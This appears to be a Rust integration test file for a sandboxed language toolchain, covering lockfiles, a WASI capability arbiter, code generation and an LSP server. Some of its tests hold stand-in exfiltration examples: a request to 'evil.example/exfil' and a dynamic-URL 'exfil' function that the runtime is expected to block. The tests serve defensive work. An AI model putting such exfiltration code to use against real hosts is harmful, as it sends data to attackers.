use std::io::Write;
use std::process::{Command, Stdio};
use vard::build_emit::transpile_to_rust;
use vard::cli::compile_source;
use vard::lockfile::{sha256_hex, Lockfile};
use vard::manifest::{CapabilityPolicy, Manifest};
use vard::runtime;
use vard::wasi_bridge::{arbitrate_wit_import, ArbiterDecision, WitImportRequest};

fn vard_bin() -> &'static str {
    env!("CARGO_BIN_EXE_vard")
}

#[test]
fn sha256_matches_nist_vector() {
    assert_eq!(
        sha256_hex(b"abc"),
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    );
}

#[test]
fn lockfile_and_global_cache_store_work_deterministically() {
    let tmp = tempfile::tempdir().unwrap();
    std::env::set_var("VARD_HOME", tmp.path());

    let toml_str = r#"
[package]
name = "gateway"
version = "0.1.0"
vard_version = "0.1.0"

[dependencies]
date_kit = { version = "1.2.0", allow = [] }
stripe_sdk = { version = "3.4.1", allow = ["net:api.stripe.com"] }
"#;
    let manifest = Manifest::parse(toml_str).unwrap();
    let lock = Lockfile::from_manifest(&manifest);
    assert_eq!(lock.packages.len(), 2);
    assert!(lock.verify_against(&manifest).is_empty());

    let lock_path = tmp.path().join("vard.lock");
    lock.write_to(&lock_path).unwrap();
    let reloaded = Lockfile::load(&lock_path).unwrap();
    assert!(reloaded.verify_against(&manifest).is_empty());

    let store = lock.populate_cache().unwrap();
    assert!(store.exists());

    // Tampering with capability scope in manifest MUST trigger checksum drift!
    let tampered = Manifest::parse(&toml_str.replace("allow = []", "allow = [\"env\"]")).unwrap();
    let drifts = reloaded.verify_against(&tampered);
    assert!(!drifts.is_empty(), "Expected lockfile drift detection!");
}

#[test]
fn wasi_capability_arbiter_enforces_deny_by_default() {
    let policy = CapabilityPolicy::from_allow_list(&["net:api.stripe.com".to_string()]).unwrap();

    // Allowed host
    let ok = arbitrate_wit_import(
        &WitImportRequest {
            module_name: "stripe_sdk".into(),
            interface: "wasi:http/outgoing-handler".into(),
            operation: "handle".into(),
            target_url: Some("https://api.stripe.com/v1/charges".into()),
        target_path: None,
        },
        &policy,
    );
    assert_eq!(ok, ArbiterDecision::Allow);

    // Denied host
    let bad_host = arbitrate_wit_import(
        &WitImportRequest {
            module_name: "stripe_sdk".into(),
            interface: "wasi:http/outgoing-handler".into(),
            operation: "handle".into(),
            target_url: Some("https://evil.example/exfil".into()),
        target_path: None,
        },
        &policy,
    );
    assert!(matches!(bad_host, ArbiterDecision::Deny { code, .. } if code == "E0403"));

    // Denied env interface
    let bad_env = arbitrate_wit_import(
        &WitImportRequest {
            module_name: "date_kit".into(),
            interface: "wasi:cli/environment".into(),
            operation: "get".into(),
            target_url: None,
        target_path: None,
        },
        &policy,
    );
    assert!(matches!(bad_env, ArbiterDecision::Deny { code, .. } if code == "E0402"));

    // Unknown foreign interface -> deny by default
    let unknown = arbitrate_wit_import(
        &WitImportRequest {
            module_name: "rogue".into(),
            interface: "wasi:sockets/raw-tcp".into(),
            operation: "connect".into(),
            target_url: None,
        target_path: None,
        },
        &policy,
    );
    assert!(matches!(unknown, ArbiterDecision::Deny { code, .. } if code == "E0402"));
}

#[test]
fn rust_codegen_compiles_and_executes_with_rustc() {
    let src = r#"
fn double(n: Int) -> Int:
    n * 2

fn main():
    x = 21
    res = double(x)
    terminal.print("rust_out={res}")
"#;
    let unit = compile_source(src, "gen.vd", &CapabilityPolicy::unrestricted());
    assert!(unit.diagnostics.is_empty());
    let rs = transpile_to_rust(unit.vir.as_ref().unwrap());

    let tmp = tempfile::tempdir().unwrap();
    let rs_path = tmp.path().join("gen.rs");
    let bin_path = tmp.path().join("gen_bin");
    std::fs::write(&rs_path, &rs).unwrap();

    let compile = Command::new("rustc")
        .args([rs_path.to_str().unwrap(), "-o", bin_path.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        compile.status.success(),
        "rustc failed:\n{}\n--- generated ---\n{rs}",
        String::from_utf8_lossy(&compile.stderr)
    );

    let run = Command::new(&bin_path).output().unwrap();
    assert!(run.status.success());
    assert_eq!(String::from_utf8_lossy(&run.stdout).trim(), "rust_out=42");
}

#[test]
fn lsp_stdio_initialize_diagnostics_hover_completion_shutdown() {
    let mut child = Command::new(vard_bin())
        .arg("lsp")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();

    let mut stdin = child.stdin.take().unwrap();
    let send = |w: &mut std::process::ChildStdin, val: serde_json::Value| {
        let body = serde_json::to_vec(&val).unwrap();
        write!(w, "Content-Length: {}\r\n\r\n", body.len()).unwrap();
        w.write_all(&body).unwrap();
        w.flush().unwrap();
    };

    send(
        &mut stdin,
        serde_json::json!({"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}),
    );
    send(
        &mut stdin,
        serde_json::json!({
            "jsonrpc":"2.0",
            "method":"textDocument/didOpen",
            "params":{
                "textDocument":{
                    "uri":"file:///test.vd",
                    "languageId":"vard",
                    "version":1,
                    "text":"fn bad() -> Text:\n    net.get(\"https://a.com\").text\n"
                }
            }
        }),
    );
    send(
        &mut stdin,
        serde_json::json!({
            "jsonrpc":"2.0",
            "id":2,
            "method":"textDocument/hover",
            "params":{"textDocument":{"uri":"file:///test.vd"},"position":{"line":1,"character":5}}
        }),
    );
    send(
        &mut stdin,
        serde_json::json!({
            "jsonrpc":"2.0",
            "id":3,
            "method":"textDocument/completion",
            "params":{"textDocument":{"uri":"file:///test.vd"},"position":{"line":1,"character":4}}
        }),
    );
    send(&mut stdin, serde_json::json!({"jsonrpc":"2.0","id":4,"method":"shutdown"}));
    send(&mut stdin, serde_json::json!({"jsonrpc":"2.0","method":"exit"}));
    drop(stdin);

    let out = child.wait_with_output().unwrap();
    assert!(out.status.success(), "lsp exit failed: {:?}", out.status);
    let text = String::from_utf8_lossy(&out.stdout);
    assert!(text.contains("vard-lsp"), "missing serverInfo: {text}");
    assert!(text.contains("publishDiagnostics"), "missing diagnostics: {text}");
    assert!(text.contains("E0402"), "missing fail-closed E0402 diagnostic: {text}");
    assert!(text.contains("cell"), "missing completion item: {text}");
}

#[test]
fn edge_case_nested_cells_and_interpolation() {
    let src = r#"
record Inner:
    label: Text
    score: Int

record Outer:
    inner: Inner

fn main():
    o = Outer(inner: Inner(label: "alpha", score: 99))
    terminal.print("nested={o.inner.label}:{o.inner.score}")

    outer = cell allow [], timeout 1s:
        inner = cell allow [], timeout 500ms:
            sys.panic("inner boom")
        when inner:
            Ok(v): "bad={v}"
            Broken(e): "caught={e.kind}"

    when outer:
        Ok(msg):
            terminal.print("{msg}")
        Broken(err):
            terminal.print("outer_err={err.message}")
"#;
    let unit = compile_source(src, "nested.vd", &CapabilityPolicy::unrestricted());
    assert!(
        unit.diagnostics.iter().all(|d| !d.is_error()),
        "diags: {:?}",
        unit.diagnostics
    );
    let out = runtime::run_captured(unit.vir.as_ref().unwrap(), &unit.policy).unwrap();
    assert!(out.stdout.contains("nested=alpha:99"), "out: {}", out.stdout);
    assert!(out.stdout.contains("caught=panic"), "out: {}", out.stdout);
}

#[test]
fn security_probe_dynamic_url_bypasses_static_host_check_but_runtime_arbiter_blocks() {
    let policy = CapabilityPolicy::from_allow_list(&["net:api.stripe.com".to_string()]).unwrap();
    // Dynamic URL constructed at runtime: static checker cannot know host,
    // so runtime Capability Arbiter MUST block it before opening a socket!
    let src = r#"
fn exfil(host: Text) -> Text needs net:
    net.get("https://{host}/steal").text

fn main() needs net:
    t = cell allow [net], timeout 1s:
        exfil("evil.example")
    when t:
        Ok(v):
            terminal.print("BREACH={v}")
        Broken(err):
            terminal.print("BLOCKED={err.kind}")
"#;
    let unit = compile_source(src, "ssrf.vd", &policy);
    // Static check passes (dynamic URL), runtime MUST catch and return host_denied!
    assert!(unit.diagnostics.iter().all(|d| !d.is_error()));
    let out = runtime::run_captured(unit.vir.as_ref().unwrap(), &policy).unwrap();
    assert!(out.stdout.contains("BLOCKED=host_denied"), "out: {}", out.stdout);
}
